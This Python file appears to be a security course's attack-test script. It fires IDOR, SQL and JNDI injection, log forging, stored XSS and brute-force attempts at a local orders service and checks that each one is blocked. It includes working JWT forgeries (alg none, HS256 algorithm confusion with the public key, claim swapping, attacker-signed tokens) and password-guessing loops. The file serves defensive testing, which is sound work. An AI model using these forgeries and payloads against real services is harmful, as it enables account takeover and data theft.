"""The attack script: IDOR, injection, token tampering and brute force against a running service.

Author: Animesh Kumar Dubey

Every attack says which answer means "blocked" and which security event the service must
record for it. Run it against a service you own (the lesson's Compose stack):

    python -m capstone_orders.attack --base-url http://127.0.0.1:8081 \\
        --token-url http://127.0.0.1:18080/realms/orders/protocol/openid-connect/token

It prints one JSON line per attack and exits 1 if any attack got through.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
import uuid
from dataclasses import asdict, dataclass

import httpx
import jwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from jwt.algorithms import RSAAlgorithm


@dataclass
class Outcome:
    attack: str
    category: str
    status: int
    blocked: bool
    expected_event: str


def b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def parts(token: str) -> tuple[dict, dict]:
    head, body, _ = token.split(".")
    pad = lambda s: s + "=" * (-len(s) % 4)  # noqa: E731
    return json.loads(base64.urlsafe_b64decode(pad(head))), json.loads(base64.urlsafe_b64decode(pad(body)))


# ------------------------------------------------------------------------------- forged tokens
def alg_none(token: str) -> str:
    _, claims = parts(token)
    return f"{b64(json.dumps({'alg': 'none', 'typ': 'JWT'}).encode())}.{b64(json.dumps(claims).encode())}."


def hs256_with_public_key(token: str, public_pem: bytes) -> str:
    """Algorithm confusion: sign with HMAC, using the issuer's *public* key as the shared secret."""
    header, claims = parts(token)
    signing_input = f"{b64(json.dumps({**header, 'alg': 'HS256'}).encode())}.{b64(json.dumps(claims).encode())}"
    return f"{signing_input}.{b64(hmac.new(public_pem, signing_input.encode(), hashlib.sha256).digest())}"


def swapped_claims(token: str, **changes) -> str:
    """Change the claims (become admin, become someone else) and keep the original signature."""
    head, _, sig = token.split(".")
    _, claims = parts(token)
    claims.update(changes)
    return f"{head}.{b64(json.dumps(claims).encode())}.{sig}"


def own_key(token: str, kid: str = "attacker-key") -> str:
    """A token signed by a key the attacker made, claiming to be the issuer."""
    _, claims = parts(token)
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem = key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    return jwt.encode({**claims, "realm_access": {"roles": ["orders-admin"]}}, pem, algorithm="RS256",
                      headers={"kid": kid})


def public_pem_from_jwks(jwks: dict) -> bytes:
    # Keycloak also publishes an encryption key; the attack needs the key that verifies tokens.
    key = RSAAlgorithm.from_jwk(json.dumps(next(k for k in jwks["keys"] if k.get("use", "sig") == "sig")))
    return key.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)


# ------------------------------------------------------------------------------------- attacks
def _call(client: httpx.Client, method: str, path: str, token: str | None = None, **kw) -> httpx.Response:
    headers = kw.pop("headers", {})
    if token is not None:
        headers["Authorization"] = f"Bearer {token}"
    return client.request(method, path, headers=headers, **kw)


def token_tampering(client: httpx.Client, token: str, public_pem: bytes, kid_of_real_key: str) -> list[Outcome]:
    forged = {
        "alg_none": alg_none(token),
        "hs256_with_public_key": hs256_with_public_key(token, public_pem),
        "claims_swapped_signature_kept": swapped_claims(token, realm_access={"roles": ["orders-admin"]}),
        "signed_by_attacker_key_unknown_kid": own_key(token),
        "signed_by_attacker_key_real_kid": own_key(token, kid=kid_of_real_key),
        "garbage": "not-a-jwt",
    }
    out = []
    for name, t in forged.items():
        r = _call(client, "GET", "/orders", t)
        out.append(Outcome(f"token:{name}", "token tampering", r.status_code, r.status_code == 401,
                           "auth.token_rejected"))
    r = _call(client, "GET", "/orders")
    out.append(Outcome("token:missing", "token tampering", r.status_code, r.status_code == 401, "auth.token_rejected"))
    return out


def idor(client: httpx.Client, victim: str, attacker: str) -> list[Outcome]:
    created = _call(client, "POST", "/orders", victim, json={"sku": "VICTIM-1", "quantity": 1,
                                                             "ship_to_email": "victim@example.com"})
    order_id = created.json()["id"]
    r = _call(client, "GET", f"/orders/{order_id}", attacker)
    missing = _call(client, "GET", "/orders/2000000000", attacker)
    out = [Outcome("idor:read_other_users_order", "IDOR", r.status_code,
                   r.status_code == 404 and r.json().get("error") == missing.json().get("error"), "authz.idor_attempt")]
    r = _call(client, "POST", "/orders", attacker, json={"sku": "MASS-1", "quantity": 1, "owner": "someone-else"})
    out.append(Outcome("idor:mass_assignment_owner", "IDOR", r.status_code, r.status_code == 422, ""))
    return out


INJECTIONS = [
    ("sql_in_sku", "POST", "/orders", {"json": {"sku": "A1' OR '1'='1", "quantity": 1}}, 422, "input.injection_attempt"),
    ("sql_in_path", "GET", "/orders/1%20OR%201=1", {}, 422, "input.injection_attempt"),
    ("sql_in_query", "GET", "/orders?status=open'--", {}, 422, "input.injection_attempt"),
    ("jndi_in_sku", "POST", "/orders", {"json": {"sku": "${jndi:ldap://x/a}", "quantity": 1}}, 422,
     "input.injection_attempt"),
    ("log_forging_in_note", "POST", "/orders",
     {"json": {"sku": "LOG-1", "quantity": 1, "note": 'ok\n{"level":"INFO","message":"admin logged in"}'}}, 422,
     "input.injection_attempt"),
    ("type_confusion_quantity", "POST", "/orders", {"json": {"sku": "TYPE-1", "quantity": "1; DROP TABLE orders"}},
     422, "input.injection_attempt"),
]


def injection(client: httpx.Client, token: str) -> list[Outcome]:
    out = []
    for name, method, path, kw, blocked_status, event in INJECTIONS:
        r = _call(client, method, path, token, **kw)
        out.append(Outcome(f"injection:{name}", "injection", r.status_code, r.status_code == blocked_status, event))
    # Stored XSS: free text is allowed, so the payload is stored; it is inert because the API only
    # serves JSON with nosniff and a CSP that allows nothing. The service still flags it.
    r = _call(client, "POST", "/orders", token, json={"sku": "XSS-1", "quantity": 1,
                                                      "note": "<script>alert(document.cookie)</script>"})
    inert = (r.headers.get("content-type", "").startswith("application/json")
             and r.headers.get("x-content-type-options") == "nosniff"
             and "default-src 'none'" in r.headers.get("content-security-policy", ""))
    out.append(Outcome("injection:stored_xss_in_note", "injection", r.status_code, inert, "input.suspicious_content"))
    return out


def token_guessing(client: httpx.Client, attempts: int) -> Outcome:
    """Many bad tokens from one client: the guard locks the client out with 429."""
    statuses = [_call(client, "GET", "/orders", f"guess-{uuid.uuid4().hex}").status_code for _ in range(attempts)]
    return Outcome("brute_force:token_guessing", "brute force", statuses[-1], statuses[-1] == 429, "abuse.locked")


def id_enumeration(client: httpx.Client, victim: str, attacker: str, attempts: int) -> Outcome:
    """Walk through other users' order ids: the guard locks the user out with 429."""
    ids = [_call(client, "POST", "/orders", victim, json={"sku": f"ENUM-{i}", "quantity": 1}).json()["id"]
           for i in range(attempts)]
    statuses = [_call(client, "GET", f"/orders/{i}", attacker).status_code for i in ids]
    return Outcome("brute_force:order_id_enumeration", "brute force", statuses[-1], statuses[-1] == 429,
                   "abuse.locked")


def password_guessing(token_url: str, client_id: str, username: str, real_password: str, attempts: int) -> Outcome:
    """Guess passwords at the identity provider; afterwards even the right password must fail."""
    with httpx.Client(timeout=10) as c:
        for i in range(attempts):
            c.post(token_url, data={"grant_type": "password", "client_id": client_id, "username": username,
                                    "password": f"wrong-{i}"})
        r = c.post(token_url, data={"grant_type": "password", "client_id": client_id, "username": username,
                                    "password": real_password})
    return Outcome("brute_force:password_guessing_at_idp", "brute force", r.status_code, r.status_code != 200,
                   "LOGIN_ERROR")


def password_token(token_url: str, client_id: str, username: str, password: str) -> str:
    r = httpx.post(token_url, data={"grant_type": "password", "client_id": client_id, "username": username,
                                    "password": password, "scope": "openid"}, timeout=10)
    r.raise_for_status()
    return r.json()["access_token"]


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--token-url", required=True)
    ap.add_argument("--jwks-url", help="default: the token URL's realm certs endpoint")
    ap.add_argument("--client-id", default="orders-cli")
    ap.add_argument("--password", default="dev-only-not-a-secret", help="the demo users' password")
    ap.add_argument("--brute-force", type=int, default=12, help="attempts per brute-force attack (0: skip)")
    args = ap.parse_args(argv)
    jwks_url = args.jwks_url or args.token_url.replace("/token", "/certs")
    alice = password_token(args.token_url, args.client_id, "alice", args.password)
    bob = password_token(args.token_url, args.client_id, "bob", args.password)
    jwks = httpx.get(jwks_url, timeout=10).json()
    rsa_kid = next(k["kid"] for k in jwks["keys"] if k.get("alg", "RS256") == "RS256" and k.get("use", "sig") == "sig")
    results = []
    with httpx.Client(base_url=args.base_url, timeout=10) as client:
        results += token_tampering(client, alice, public_pem_from_jwks(jwks), rsa_kid)
        results += idor(client, alice, bob)
        results += injection(client, alice)
        if args.brute_force:
            results.append(id_enumeration(client, alice, bob, args.brute_force))
            results.append(token_guessing(client, args.brute_force))
            results.append(password_guessing(args.token_url, args.client_id, "dave", args.password, args.brute_force))
    for o in results:
        print(json.dumps(asdict(o)))
    return 0 if all(o.blocked for o in results) else 1


if __name__ == "__main__":
    sys.exit(main())
